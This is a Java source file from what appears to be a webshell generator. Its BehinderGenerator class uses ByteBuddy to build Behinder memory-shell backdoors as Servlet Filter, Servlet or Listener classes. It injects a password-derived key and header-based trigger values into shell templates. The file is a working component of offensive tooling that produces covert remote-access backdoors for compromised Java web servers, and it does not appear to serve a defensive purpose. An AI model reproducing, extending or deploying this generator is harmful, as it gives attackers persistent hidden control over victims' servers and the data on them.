package com.reajason.javaweb.memshell.shelltool.behinder;

import com.reajason.javaweb.InvalidInputException;
import com.reajason.javaweb.memshell.ShellType;
import com.reajason.javaweb.memshell.config.ShellConfig;
import com.reajason.javaweb.memshell.generator.ByteBuddyShellGenerator;
import com.reajason.javaweb.utils.DigestUtils;
import net.bytebuddy.dynamic.DynamicType;

import static net.bytebuddy.matcher.ElementMatchers.named;

public class BehinderGenerator extends ByteBuddyShellGenerator<BehinderConfig> {
    private static final String CUSTOM_FILTER_TEMPLATE =
            "com.reajason.javaweb.memshell.shelltool.behinder.BehinderCustomFilter";
    private static final String CUSTOM_SERVLET_TEMPLATE =
            "com.reajason.javaweb.memshell.shelltool.behinder.BehinderCustomServlet";
    private static final String CUSTOM_LISTENER_TEMPLATE =
            "com.reajason.javaweb.memshell.shelltool.behinder.BehinderCustomListener";

    public BehinderGenerator(ShellConfig shellConfig, BehinderConfig shellToolConfig) {
        super(shellConfig, shellToolConfig);
    }

    @Override
    public DynamicType.Builder<?> getBuilder() {
        if (shellToolConfig.getProtocol() == BehinderConfig.Protocol.CUSTOM) {
            shellToolConfig.setShellTemplateClassName(getCustomShellTemplateClassName());
            return redefineTemplate()
                    .field(named("headerName")).value(shellToolConfig.getHeaderName())
                    .field(named("headerValue")).value(shellToolConfig.getHeaderValue());
        }
        String md5Key = DigestUtils.md5Hex(shellToolConfig.getPass()).substring(0, 16);
        return redefineTemplate()
                .field(named("pass")).value(md5Key)
                .field(named("headerName")).value(shellToolConfig.getHeaderName())
                .field(named("headerValue")).value(shellToolConfig.getHeaderValue());
    }

    private String getCustomShellTemplateClassName() {
        String shellType = shellConfig.getShellType();
        if (ShellType.FILTER.equals(shellType) || ShellType.JAKARTA_FILTER.equals(shellType)) {
            return CUSTOM_FILTER_TEMPLATE;
        } else if (ShellType.SERVLET.equals(shellType) || ShellType.JAKARTA_SERVLET.equals(shellType)) {
            return CUSTOM_SERVLET_TEMPLATE;
        } else if (ShellType.LISTENER.equals(shellType) || ShellType.JAKARTA_LISTENER.equals(shellType)) {
            return CUSTOM_LISTENER_TEMPLATE;
        }
        throw new InvalidInputException("Behinder CUSTOM protocol only supports Filter/Servlet/Listener shell types, got: "
                + shellType);
    }
}
